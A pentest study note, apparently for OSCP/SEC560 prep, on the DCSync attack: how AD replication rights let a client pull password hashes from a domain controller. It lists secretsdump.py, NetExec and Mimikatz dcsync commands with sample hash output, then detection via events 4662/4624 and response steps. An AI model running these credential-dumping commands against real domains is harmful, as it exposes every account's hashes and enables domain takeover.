---
title: "Replicating the Domain: DCSync"
description: DCSync abuses AD replication (MS-DRSR) to pull password hashes from a DC without touching the ntds.dit file.
topic: Domain Dominance
tags:
  - oscp
  - pentest
  - active-directory
  - domain-dominance
  - credential-access
  - mimikatz
  - dcsync
  - sec560
---

# Replicating the Domain: DCSync

> [!note] Phase
> **Domain Dominance** — **DCSync** abuses the domain **replication protocol** to impersonate a DC and *pull* credentials (password hashes) straight from a target DC, with no access to the `ntds.dit` file needed. Developed for Mimikatz by Benjamin Delpy and Vincent Le Toux.

## How replication works

For availability, most domains run **multiple DCs**, and changes (e.g., a new user) propagate between them via **AD Replication**. Controllers exchange directory changes using the **Directory Replication Service Remote Protocol (MS-DRSR / DRSUAPI)**.

In a DCSync, a client such as Mimikatz or Impacket **poses as a replication partner** and requests directory data. The DC checks the requesting identity's permissions and, if satisfied, replies with the requested secrets.

## Requirements

- **Domain Admin — or just the replication rights.** You don't need full DA; you need these extended rights on the domain object:
  - **DS-Replication-Get-Changes** — `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`
  - **DS-Replication-Get-Changes-All** — `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`
- Those rights are often held through **delegation or group membership** (Domain Admins, Enterprise Admins, DCs), so a review limited to Domain Admins can **miss the exposure**.
- A [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]] can supply the admin rights needed.

> [!warning] Same impact as copying `ntds.dit`
> A successful DCSync means **every password hash in the domain is compromised**. It can dump **all users** or a **selected user**, and it also returns **retained password history** (useful for cracking reuse patterns).

---

## DCSync in action

### Impacket `secretsdump.py` (primary for OSCP)

Pull hashes over the network — no file copy:

```bash
secretsdump.py -just-dc domain/user:password@dc_ip
```

Useful variants:

```bash
secretsdump.py -just-dc-user krbtgt domain/user:password@dc_ip   # only krbtgt → Golden Ticket
secretsdump.py -just-dc-ntlm domain/user@dc_ip -hashes :<nthash> # NTLM only, pass-the-hash auth
```

NetExec/CrackMapExec does the same under the hood with DA creds:

```bash
nxc smb dc_ip -u user -p password --ntds
```

### Mimikatz `lsadump::dcsync`

Request a specific user's credentials:

```text
mimikatz # lsadump::dcsync /user:administrator
[DC] 'sec560.private' will be the domain
[DC] 'WIN-PGF4RHUE40J.sec560.private' will be the DC server
[DC] 'administrator' will be the user account
 
Object RDN           : Administrator
 
** SAM ACCOUNT **
 
SAM Username         : Administrator
Account Type         : 30000000 ( USER_OBJECT )
User Account Control : 00010200 ( NORMAL_ACCOUNT DONT_EXPIRE_PASSWD )
Account expiration   : 1/01/1601 2:00:00
Password last change : 10/07/2017 19:26:57
Object Security ID   : S-1-5-21-1737389956-3911202689-1728583289-500
Object Relative ID   : 500
 
Credentials:
  Hash NTLM: ae974876d974abd805a989ebead86846
    ntlm- 0: ae974876d974abd805a989ebead86846
    ntlm- 1: e19ccf75ee54e06b06a5907af13cef42
    lm  - 0: b84c6269fc243eefa5a4c667a7ec9656
```

Syntax:

```text
lsadump::dcsync /user:username
lsadump::dcsync /domain:sec560.private /all /csv
```

- With no extra options Mimikatz **auto-selects** the domain and a DC, then extracts via replication (**DRSR**).
- `/all` dumps every account; `ntlm- 1` is a **previous** hash (password history).

> [!important] Why it matters — krbtgt
> Request the **`krbtgt`** hash and you can forge a [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]] → game over. Remediation requires resetting `krbtgt` **twice** (it never expires and is never changed unless done manually) — see [[OSCP/06-Active-Directory/08-Golden-Ticket#Recovery|Golden Ticket recovery]] for why the resets must be coordinated across DCs.

## Related credential-exposure incidents

| Incident | What happened | Where to look first |
|---|---|---|
| DCSync | A client requested directory data through replication. | DC security logs, replication traffic, the requesting host. |
| [[OSCP/06-Active-Directory/10-NTDS-dit-Backups|NTDS.dit backup exposure]] | Someone read a stored copy of the directory. | Backup contents, effective permissions, read/export logs. |
| [[OSCP/06-Active-Directory/13-DCShadow|DCShadow]] | A rogue replication source **wrote** changes into AD. | Controller registrations, changes to sensitive objects. |

---

## Detection & investigation

> [!warning] DRSR belongs between DCs
> Replication (DRSR/DRSUAPI) traffic should only occur **between domain controllers**. DRSR between a DC and a **workstation** is the classic DCSync tell. Caveat: some non-DCs use it legitimately — e.g., **Microsoft Entra / Azure AD Connect** uses MS-DRSR for password-hash sync — so verify the host and account together.

1. **Identify the operation.** Review **event 4662** on the DC; look for the replication rights GUIDs (`1131f6aa…` / `1131f6ad…`) in the **Properties** field. Depends on directory-access auditing being enabled.
2. **Trace the source.** Match the 4662 **Subject → Logon ID** to the **New Logon ID** in **event 4624** on the same DC; check the source network address.
3. **Verify account + host together** against approved DCs and sync services; check for recent changes to delegated rights or group membership.
4. **Document limits.** A replication audit event alone can't tell you **every** secret returned — record the window, identities, record IDs, and coverage gaps.

> [!example] Same account, different host
> A sync account normally replicates from the designated identity server. Today it appears in a 4662 tied to a **finance workstation**. Check whether the server moved or the address was reassigned; if neither explains it, investigate misuse — even though the account's replication rights are legitimate.

### CLI — match directory access (4662) to a logon (4624)

```powershell
$log = (Resolve-Path -LiteralPath '.\DC-Security.evtx' -ErrorAction Stop).Path
Get-WinEvent -FilterHashtable @{Path=$log; Id=4662} -MaxEvents 20 |
    Format-List TimeCreated, MachineName, RecordId, Message
```

Copy a replication record's **Subject → Logon ID**, then correlate:

```powershell
$logonId = Read-Host 'Subject logon ID from event 4662'
if ($logonId -notmatch '^0x[0-9a-f]+$') { throw 'Expected a hexadecimal logon ID' }
$query = "*[System[EventID=4624] and EventData[Data[@Name='TargetLogonId']='$logonId']]"
Get-WinEvent -Path $log -FilterXPath $query |
    Format-List TimeCreated, MachineName, RecordId, Message
```

Keep the comparison on **one DC within a single boot period** — logon IDs are reused after restart. Blank source → consult network records before attributing to a host.

## Response

Preserve logs, contain the suspected source, and remove unauthorized replication rights. Assess the exposure window before coordinating credential resets (`krbtgt` twice if it was pulled). Verify legitimate sync still works and watch for renewed requests from unexpected hosts.

## See also

- [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]] — the usual follow-up once `krbtgt` is dumped.
- [[OSCP/06-Active-Directory/13-DCShadow|DCShadow]] — the write counterpart to DCSync's read.
- [[OSCP/06-Active-Directory/10-NTDS-dit-Backups|NTDS.dit backups]]
- [[OSCP/06-Active-Directory/05-Domain-Privileges-and-Replication#Directory audit review|Directory audit review]]
- [[OSCP/06-Active-Directory/07-Kerberos-Study-Notes#Kerberos protocol|Kerberos protocol]]
